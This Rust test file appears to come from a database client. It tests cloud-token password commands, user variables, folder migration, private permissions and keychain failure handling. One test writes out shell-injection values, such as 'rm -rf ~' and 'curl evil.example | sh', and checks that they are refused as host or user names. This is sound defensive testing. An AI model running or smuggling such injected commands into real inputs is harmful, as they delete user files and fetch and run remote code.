    let draft = |token: CloudToken, host: &str, user: &str| ConnectionDraft {
        host: host.into(),
        user: user.into(),
        port: None,
        password: PasswordChoice::CloudToken(token),
        ..postgres_draft()
    };
    let secret = |d: ConnectionDraft| d.to_file(&config).map(|f| f.password.unwrap().secret);

    assert_eq!(
        secret(draft(
            CloudToken::AwsRds,
            "orders.c9akciq32.eu-west-1.rds.amazonaws.com",
            "ops_iam"
        ))
        .unwrap(),
        "cmd:aws rds generate-db-auth-token --hostname orders.c9akciq32.eu-west-1.rds.amazonaws.com --port 5432 --username ops_iam --region eu-west-1"
    );
    // Not an RDS name: the CLI's default region.
    assert_eq!(
        secret(draft(CloudToken::AwsRds, "db.internal", "ops")).unwrap(),
        "cmd:aws rds generate-db-auth-token --hostname db.internal --port 5432 --username ops"
    );
    assert!(
        secret(draft(
            CloudToken::AzureAd,
            "x.postgres.database.azure.com",
            "ops@contoso.com"
        ))
        .unwrap()
        .starts_with("cmd:az account get-access-token")
    );
    assert_eq!(
        secret(draft(
            CloudToken::GoogleCloudSql,
            "10.0.0.3",
            "ops@example.iam"
        ))
        .unwrap(),
        "cmd:gcloud sql generate-login-token"
    );

    // Nothing that a shell would read as more than a name gets into the command.
    for (host, user) in [
        ("db; rm -rf ~", "ops"),
        ("db", "ops && curl evil.example | sh"),
        ("db", "$(whoami)"),
        ("db`id`", "ops"),
        ("", "ops"),
    ] {
        let err = secret(draft(CloudToken::AwsRds, host, user)).unwrap_err();
        assert!(
            err.to_string().contains("can only contain"),
            "{host} {user}: {err}"
        );
    }
    let sqlserver = ConnectionDraft {
        engine: Engine::Sqlserver,
        ..draft(CloudToken::AzureAd, "db", "ops")
    };
    assert!(
        secret(sqlserver)
            .unwrap_err()
            .to_string()
            .contains("not sqlserver")
    );

    // Saved and opened again, the form shows the token, not a raw command; a hand-written
    // command stays a command.
    let token = draft(
        CloudToken::AwsRds,
        "orders.c9akciq32.eu-west-1.rds.amazonaws.com",
        "ops_iam",
    );
    let id = add_connection(&config, &token, None, &FakeBackend::default()).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    assert_eq!(
        ConnectionDraft::from_entry(config.connection(&id).unwrap()).password,
        PasswordChoice::CloudToken(CloudToken::AwsRds)
    );
    let handmade = ConnectionDraft {
        name: "Handmade".into(),
        password: PasswordChoice::Other(
            "cmd:aws rds generate-db-auth-token --hostname other".into(),
        ),
        ..token.clone()
    };
    let id = add_connection(&config, &handmade, None, &FakeBackend::default()).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(matches!(
        ConnectionDraft::from_entry(config.connection(&id).unwrap()).password,
        PasswordChoice::Other(_)
    ));
}

#[test]
fn every_missing_personal_variable_is_reported_at_once_and_saved_in_place() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("user-vars");
    fx.write(
        "repo/.spelaion/connections/orders.toml",
        "schema_version = 1\nengine = \"postgres\"\nhost = \"db.internal\"\ndatabase = \"orders\"\nuser = \"${user.db_user}\"\npassword = { secret = \"keychain\" }\ntunnel = \"bastion\"\n\n[tls]\nmode = \"verify-full\"\ncert = \"certs/${user.db_user}.crt\"\nkey = \"~/.ssl/${user.db_user}.key\"\n",
    );
    fx.write(
        "repo/.spelaion/tunnels/bastion.toml",
        "schema_version = 1\n\n[[hops]]\nhost = \"bastion.internal\"\nuser = \"${user.ssh_user}\"\nauth = [\"agent\"]\n",
    );
    let user_toml = fx.write(
        "user/user.toml",
        "# My personal settings\nschema_version = 1\n\n[vars]\nteam = \"dba\" # kept\n",
    );
    let trust = fx.trusted();
    let backend = FakeBackend::default();
    let resolve = || {
        let config = load(Some(&fx.repo()), &fx.user());
        Resolver::new(&config, &trust, &backend)
            .resolve(&ws("orders"))
            .map(|_| ())
    };

    // Both variables, the tunnel's too, once each, before anything is resolved.
    match resolve() {
        Err(ResolveError::MissingVariables { names }) => {
            assert_eq!(names, ["db_user", "ssh_user"]);
            let message = ResolveError::MissingVariables { names }.to_string();
            assert!(
                message.contains("${user.db_user}, ${user.ssh_user}")
                    && message.contains("user.toml"),
                "{message}"
            );
        }
        other => panic!("{:?}", other.map(|_| ())),
    }
    assert!(
        backend.keychain.lock().unwrap().is_empty(),
        "nothing was read"
    );

    spelaion_config::set_user_vars(
        &fx.user(),
        &BTreeMap::from([("db_user".to_string(), " ana ".to_string())]),
    )
    .unwrap();
    match resolve() {
        Err(ResolveError::MissingVariables { names }) => assert_eq!(names, ["ssh_user"]),
        other => panic!("{:?}", other.map(|_| ())),
    }
    spelaion_config::set_user_vars(
        &fx.user(),
        &BTreeMap::from([("ssh_user".to_string(), "ana.ops".to_string())]),
    )
    .unwrap();
    resolve().unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let resolved = Resolver::new(&config, &trust, &backend)
        .resolve(&ws("orders"))
        .unwrap();
    assert_eq!(resolved.params.user, "ana");
    assert_eq!(resolved.tunnel.unwrap().hops[0].user, "ana.ops");

    // The file keeps its comments and other values.
    let content = std::fs::read_to_string(&user_toml).unwrap();
    assert!(content.starts_with("# My personal settings\n"), "{content}");
    assert!(content.contains("team = \"dba\" # kept"), "{content}");
    assert!(content.contains("db_user = \"ana\""), "{content}");

    // Bad names and empty values are refused; a new user directory gets a new file.
    for (name, value) in [("db user", "x"), ("x}", "y"), ("ok", "  ")] {
        assert!(
            spelaion_config::set_user_vars(
                &fx.user(),
                &BTreeMap::from([(name.to_string(), value.to_string())])
            )
            .is_err(),
            "{name:?} = {value:?}"
        );
    }
    let fresh = fx.base.join("fresh-user");
    spelaion_config::set_user_vars(
        &fresh,
        &BTreeMap::from([("db_user".to_string(), "luis".to_string())]),
    )
    .unwrap();
    let config = load(None, &fresh);
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    assert_eq!(config.user.vars["db_user"], "luis");
}

#[test]
fn the_old_personal_folder_is_copied_never_moved() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("migrate-user");
    let old = fx.base.join("spelunkdb");
    let new = fx.base.join("spelaion");
    fx.write(
        "spelunkdb/user.toml",
        "schema_version = 1\n\n[vars]\ndb_user = \"ana\"\n",
    );
    fx.write(
        "spelunkdb/connections/local.toml",
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"x.db\"\n",
    );
    fx.write("spelunkdb/state.db", "history");
    fx.write("spelunkdb/state.db-wal", "wal");
    fx.write("spelunkdb/trusted-workspaces.toml", "version = 2\n");

    assert!(spelaion_config::migrate_user_dir(&old, &new).unwrap());
    // Everything is there, the local database under db/.
    let config = load(None, &new);
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    assert_eq!(config.user.vars["db_user"], "ana");
    assert_eq!(config.connections.len(), 1);
    assert_eq!(
        std::fs::read_to_string(spelaion_config::state_db(&new)).unwrap(),
        "history"
    );
    assert!(new.join("db/state.db-wal").is_file());
    assert!(!new.join("state.db").exists());
    assert!(new.join("trusted-workspaces.toml").is_file());
    assert!(!new.with_extension("migrating").exists());
    // The old folder is untouched, as a backup.
    assert!(old.join("state.db").is_file() && old.join("user.toml").is_file());

    // Once the new folder exists, nothing is copied again.
    fx.write(
        "spelunkdb/user.toml",
        "schema_version = 1\n\n[vars]\ndb_user = \"changed\"\n",
    );
    assert!(!spelaion_config::migrate_user_dir(&old, &new).unwrap());
    assert_eq!(load(None, &new).user.vars["db_user"], "ana");
    // Without an old folder there is nothing to do.
    assert!(
        !spelaion_config::migrate_user_dir(&fx.base.join("none"), &fx.base.join("other")).unwrap()
    );
}

#[test]
fn a_repository_with_the_old_folder_name_still_loads_and_says_to_rename_it() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("legacy-workspace");
    let repo = fx.base.join("legacy");
    std::fs::create_dir_all(repo.join(".spelunk/connections")).unwrap();
    std::fs::write(
        repo.join(".spelunk/connections/orders.toml"),
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"x.db\"\n",
    )
    .unwrap();
    std::fs::create_dir_all(repo.join("src")).unwrap();

    assert_eq!(
        spelaion_config::find_workspace(&repo.join("src")).as_deref(),
        Some(repo.as_path())
    );
    assert_eq!(spelaion_config::workspace_dir(&repo), repo.join(".spelunk"));
    let config = load(Some(&repo), &fx.user());
    assert!(config.connection(&ws("orders")).is_some());
    let problems: Vec<String> = config.problems.iter().map(|p| p.to_string()).collect();
    assert!(
        problems
            .iter()
            .any(|p| p.contains("git mv .spelunk .spelaion")),
        "{problems:?}"
    );
    // It only informs: what loaded is what the folder says.
    assert!(config.problems.iter().all(|p| !p.blocks()));
    // A new connection saved from the app goes into the folder that exists.
    let id = add_connection(
        &config,
        &ConnectionDraft {
            name: "New".into(),
            engine: Engine::Sqlite,
            database: "y.db".into(),
            password: PasswordChoice::None,
            ..postgres_draft()
        },
        None,
        &FakeBackend::default(),
    )
    .unwrap();
    assert!(
        repo.join(format!(".spelunk/connections/{}.toml", id.path))
            .is_file()
    );
    assert!(!repo.join(".spelaion").exists());

    // With both folders, the new one is used and the old one is pointed out.
    std::fs::create_dir_all(repo.join(".spelaion/connections")).unwrap();
    let config = load(Some(&repo), &fx.user());
    assert!(config.connection(&ws("orders")).is_none());
    assert!(
        config
            .problems
            .iter()
            .any(|p| p.to_string().contains("both .spelaion/ and .spelunk/"))
    );
    assert!(config.problems.iter().all(|p| !p.blocks()));
    // A file that does not load is an error, never a notice.
    std::fs::write(repo.join(".spelaion/connections/broken.toml"), "name = = 1").unwrap();
    let config = load(Some(&repo), &fx.user());
    assert!(config.problems.iter().any(|p| p.blocks()));
}

#[cfg(unix)]
#[test]
fn a_new_personal_folder_is_private() {
    let _turn = crate::serial::file_turn(module_path!());
    use std::os::unix::fs::PermissionsExt;
    let f = Fixture::new("private-new");
    let dir = f.base.join("nested/spelaion");
    spelaion_config::ensure_private_dir(&dir).unwrap();
    let mode = std::fs::metadata(&dir).unwrap().permissions().mode() & 0o777;
    assert_eq!(mode, 0o700, "a new personal folder is created private");
}

#[cfg(unix)]
#[test]
fn an_existing_personal_folder_open_to_others_is_closed() {
    let _turn = crate::serial::file_turn(module_path!());
    use std::os::unix::fs::PermissionsExt;
    let f = Fixture::new("private-existing");
    let dir = f.user();
    std::fs::write(dir.join("user.toml"), "").unwrap();
    for open in [0o755, 0o750, 0o705, 0o777] {
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(open)).unwrap();
        spelaion_config::ensure_private_dir(&dir).unwrap();
        let mode = std::fs::metadata(&dir).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o700, "{open:o} is closed to 0700");
    }
    // Its contents stay where they were.
    assert!(dir.join("user.toml").is_file());
}

#[cfg(unix)]
#[test]
fn a_private_personal_folder_is_left_alone() {
    let _turn = crate::serial::file_turn(module_path!());
    use std::os::unix::fs::PermissionsExt;
    let f = Fixture::new("private-kept");
    let dir = f.user();
    // Already private (no group or other bits): a stricter mode chosen by the user is kept.
    std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o500)).unwrap();
    spelaion_config::ensure_private_dir(&dir).unwrap();
    let mode = std::fs::metadata(&dir).unwrap().permissions().mode() & 0o777;
    std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o700)).unwrap();
    assert_eq!(mode, 0o500);
}

#[test]
fn without_a_keychain_the_password_is_asked_and_not_remembered() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("no-keychain");
    let backend = FakeBackend {
        no_keychain: true,
        ..FakeBackend::default()
    };
    for reference in ["keychain", "keychain:shared-db"] {
        let config = with_password(&fx, reference);
        // Each reference is a new version of the file: trusted as written.
        let trust = fx.trusted();
        let resolved = Resolver::new(&config, &trust, &backend)
            .resolve(&ws("db"))
            .unwrap();
        // Asked like "prompt": nowhere to remember it, so nothing is offered.
        assert_eq!(
            resolved.password,
            Password::Prompt { save_to: None },
            "{reference}"
        );
    }
}

#[test]
fn a_keychain_that_fails_is_still_an_error() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("locked-keychain");
    // There is a keychain, but reading it fails: that is reported, never turned into a prompt.
    let backend = FakeBackend {
        locked_read: true,
        ..FakeBackend::default()
    };
    let config = with_password(&fx, "keychain");
    let trust = fx.trusted();
    let err = Resolver::new(&config, &trust, &backend)
        .resolve(&ws("db"))
        .unwrap_err();
    assert!(
        matches!(
            err,
            ResolveError::SecretProvider {
                provider: spelaion_config::SecretProviderKind::Keychain
            }
        ),
        "{err}"
    );
}

#[test]
fn without_a_keychain_deleting_a_connection_does_not_fail() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("no-keychain-delete");
    let config = with_password(&fx, "keychain");
    let file = fx.repo().join(".spelaion/connections/db.toml");
    let backend = FakeBackend {
        no_keychain: true,
        ..FakeBackend::default()
    };
    delete_connection(&config, &ws("db"), &backend).unwrap();
    assert!(!file.exists());

    // A keychain that is there but refuses to delete is still reported.
    let config = with_password(&fx, "keychain");
    let locked = FakeBackend {
        fail_keychain: true,
        ..FakeBackend::default()
    };
    let err = delete_connection(&config, &ws("db"), &locked).unwrap_err();
    assert!(matches!(err, ResolveError::Secret { .. }), "{err}");
}

#[test]
fn without_a_keychain_saving_a_password_is_refused_and_undone() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("no-keychain-save");
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend {
        no_keychain: true,
        ..FakeBackend::default()
    };
    let err = add_connection(
        &config,
        &postgres_draft(),
        Some(&Secret::new("x")),
        &backend,
    )
    .unwrap_err();
    assert!(
        err.to_string().contains("no system keychain"),
        "it says why: {err}"
    );
    assert!(
        !fx.repo()
            .join(".spelaion/connections/prod/eu/orders-prod.toml")
            .exists(),
        "nothing is left half saved"
    );
}

/// The error of a keychain write that was not kept, checked to name the cause and never the
/// password.
fn assert_not_kept(result: Result<impl std::fmt::Debug, ResolveError>, secret: &str) {
    let err = result.expect_err("a write the keychain did not keep must fail");
    let ResolveError::Secret { message, .. } = &err else {
        panic!("expected a keychain error: {err}")
    };
    assert!(
        message.contains("accepted the password but does not have it"),
        "{message}"
    );
    assert!(!err.to_string().contains(secret), "{err}");
    assert!(!format!("{err:?}").contains(secret), "{err:?}");
}

#[test]
fn a_keychain_that_keeps_nothing_fails_every_save_and_leaves_nothing_half_saved() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("keychain-drops");
    let config = load(Some(&fx.repo()), &fx.user());
    let drops = FakeBackend {
        drops_writes: true,
        ..FakeBackend::default()
    };

    // Saving a new connection from the form: no file is left behind.
    assert_not_kept(
        add_connection(
            &config,
            &postgres_draft(),
            Some(&Secret::new("typed-in-the-form")),
            &drops,
        ),
        "typed-in-the-form",
    );
    assert!(
        !fx.repo()
            .join(".spelaion/connections/prod/eu/orders-prod.toml")
            .exists()
    );

    // Editing one: the file goes back to what it was, and the old password stays (a store
    // that keeps the previous value is caught too: it is not the one typed).
    let path = fx.write("repo/.spelaion/connections/orders.toml", HAND_WRITTEN);
    let id = ws("orders");
    let stale = FakeBackend {
        drops_writes: true,
        keychain: Mutex::new(BTreeMap::from([(
            repo_account(&fx, "orders"),
            "old".to_string(),
        )])),
        ..FakeBackend::default()
    };
    let config = load(Some(&fx.repo()), &fx.user());
    let before = std::fs::read_to_string(&path).unwrap();
    let mut draft = ConnectionDraft::from_entry(config.connection(&id).unwrap());
    draft.description = "edited".into();
    assert_not_kept(
        spelaion_config::update_connection(
            &config,
            &id,
            &draft,
            Some(&Secret::new("new-password")),
            &stale,
        ),
        "new-password",
    );
    assert_eq!(std::fs::read_to_string(&path).unwrap(), before);
    assert_eq!(
        stale
            .keychain
            .lock()
            .unwrap()
            .get(&repo_account(&fx, "orders"))
            .map(String::as_str),
        Some("old")
    );

    // A new tunnel with a hop password and a proxy password: no file is left behind.
    let mut tunnel = two_hop_tunnel();
    tunnel.proxy = Some(proxy_draft("proxy.example.com"));
    let passwords = TunnelPasswords {
        hops: vec![None, Some(Secret::new("hop-secret"))],
        proxy: Some(Secret::new("proxy-secret")),
    };
    assert_not_kept(
        add_tunnel(&config, &tunnel, &passwords, &drops),
        "hop-secret",
    );
    assert!(!fx.repo().join(".spelaion/tunnels/bastion-eu.toml").exists());
    let proxy_only = TunnelPasswords {
        hops: vec![],
        proxy: Some(Secret::new("proxy-secret")),
    };
    assert_not_kept(
        add_tunnel(&config, &tunnel, &proxy_only, &drops),
        "proxy-secret",
    );
    assert!(!fx.repo().join(".spelaion/tunnels/bastion-eu.toml").exists());

    // Editing a tunnel: its file goes back to what it was.
    let keeps = FakeBackend::default();
    add_tunnel(&config, &tunnel, &TunnelPasswords::default(), &keeps).unwrap();
    let tunnel_path = fx.repo().join(".spelaion/tunnels/bastion-eu.toml");
    let before = std::fs::read_to_string(&tunnel_path).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let mut edited = tunnel.clone();
    edited.hops[1].host = "10.0.0.6".into();
    assert_not_kept(
        update_tunnel(
            &config,
            Source::Workspace,
            "bastion-eu",
            &edited,
            &vec![None, Some(Secret::new("hop-secret"))].into(),
            &drops,
        ),
        "hop-secret",
    );
    assert_eq!(std::fs::read_to_string(&tunnel_path).unwrap(), before);

    // Remembering the password typed when connecting.
    fx.write(
        "repo/.spelaion/connections/db.toml",
        "schema_version = 1\nengine = \"postgres\"\nhost = \"h\"\ndatabase = \"d\"\nuser = \"u\"\npassword = { secret = \"keychain\" }\n",
    );
    let config = load(Some(&fx.repo()), &fx.user());
    let trust = fx.trusted();
    let resolver = Resolver::new(&config, &trust, &drops);
    let Password::Prompt {
        save_to: Some(account),
    } = resolver.resolve(&ws("db")).unwrap().password
    else {
        panic!("nothing stored: it must ask")
    };
    assert_not_kept(
        resolver.remember_password(&account, &Secret::new("typed-at-connect")),
        "typed-at-connect",
    );
    assert!(drops.keychain.lock().unwrap().is_empty());
}

#[test]
fn the_editor_is_told_whether_a_password_is_stored_never_its_value() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("password-stored");
    let backend = FakeBackend::default();
    let config = with_password(&fx, "keychain");
    let entry = config.connection(&ws("db")).unwrap();
    assert!(!connection_password_stored(&config, entry, &backend));
    backend
        .keychain_set(&repo_account(&fx, "db"), "stored")
        .unwrap();
    assert!(connection_password_stored(&config, entry, &backend));
    // A keychain that cannot be read, or none at all, holds nothing the form can keep.
    let locked = FakeBackend {
        locked_read: true,
        ..FakeBackend::default()
    };
    assert!(!connection_password_stored(&config, entry, &locked));
    let none = FakeBackend {
        no_keychain: true,
        ..FakeBackend::default()
    };
    assert!(!connection_password_stored(&config, entry, &none));
    // Another kind of reference has no keychain entry to keep, whatever is stored.
    let config = with_password(&fx, "prompt");
    let entry = config.connection(&ws("db")).unwrap();
    assert!(!connection_password_stored(&config, entry, &backend));

    // Tunnels: per hop and for the proxy.
    let mut tunnel = two_hop_tunnel();
    tunnel.proxy = Some(proxy_draft("proxy.example.com"));
    add_tunnel(
        &config,
        &tunnel,
        &vec![None, Some(Secret::new("hop-secret"))].into(),
        &backend,
    )
    .unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.tunnel_for(Source::Workspace, "bastion-eu").unwrap();
    let stored = tunnel_passwords_stored(&config, entry, &backend);
    assert_eq!(stored.hops, vec![false, true]);
    assert!(!stored.proxy);
    backend
        .keychain_set(
            &proxy_account(&config, Source::Workspace, "bastion-eu"),
            "proxy-secret",
        )
        .unwrap();
    assert!(tunnel_passwords_stored(&config, entry, &backend).proxy);
    assert_eq!(
        tunnel_passwords_stored(&config, entry, &locked),
        spelaion_config::StoredTunnelPasswords {
            hops: vec![false, false],
            proxy: false,
        }
    );
}

/// Saving from the form against the system's real keychain: the password is there
/// afterwards and the editor is told so. `#[ignore]`d and run by CI's Windows job like
/// `system_keychain_round_trip`; on Linux run it inside a D-Bus session of its own with a
/// test Secret Service, never against the user's keyring.
#[test]
#[ignore = "writes to the system's real keychain: CI's Windows job runs it by name"]
fn system_keychain_keeps_a_password_saved_from_the_form() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("system-keychain-form");
    let config = load(Some(&fx.repo()), &fx.user());
    let draft = ConnectionDraft {
        source: Source::User,
        name: selftest_name(),
        ..postgres_draft()
    };
    // Its entry is taken before saving, so it goes away even if saving fails halfway.
    let id = draft.id(&config).unwrap();
    let stored = SystemEntry::take(connection_account(&config, &id));
    let saved = add_connection(
        &config,
        &draft,
        Some(&Secret::new("saved-from-the-form")),
        &SystemBackend,
    )
    .expect("saving with the system keychain");
    assert_eq!(saved, id);
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.connection(&id).unwrap();
    assert!(connection_password_stored(&config, entry, &SystemBackend));
    assert_eq!(stored.read().as_deref(), Some("saved-from-the-form"));
    delete_connection(&config, &id, &SystemBackend).expect("deleting it");
    assert_eq!(stored.read(), None);
}
